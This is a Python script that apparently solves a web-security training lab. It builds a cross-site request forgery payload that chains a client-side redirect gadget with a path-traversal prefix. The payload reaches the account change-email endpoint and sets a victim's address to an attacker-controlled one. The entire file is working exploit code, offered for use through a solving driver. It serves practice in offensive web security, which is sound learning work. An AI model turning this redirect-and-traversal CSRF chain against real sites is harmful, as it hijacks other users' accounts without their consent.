#!/usr/bin/env python3
from urllib.parse import quote

from lib.client import origin
from lib.csrf import bypasses, driver


def main() -> None:
    ap = driver.arg_parser()
    ap.add_argument("--email", default="attacker@evil-user.net", help="victim's new email")
    ap.add_argument("--redirect", default="/post/comment/confirmation", help="client-side redirect gadget path")
    ap.add_argument("--redirect-param", default="postId", help="parameter the gadget builds the path from")
    ap.add_argument("--traversal", default="1/../..", help="path traversal prefix reaching the site root")
    args = ap.parse_args()
    lab = origin(args.url)
    target = f"{args.traversal}/my-account/change-email?email={quote(args.email)}%26submit=1"
    url = f"{lab}{args.redirect}?{args.redirect_param}={target}"
    args.payload = bypasses.Nav(url).html()
    driver.report(driver.solve(args))


if __name__ == "__main__":
    main()
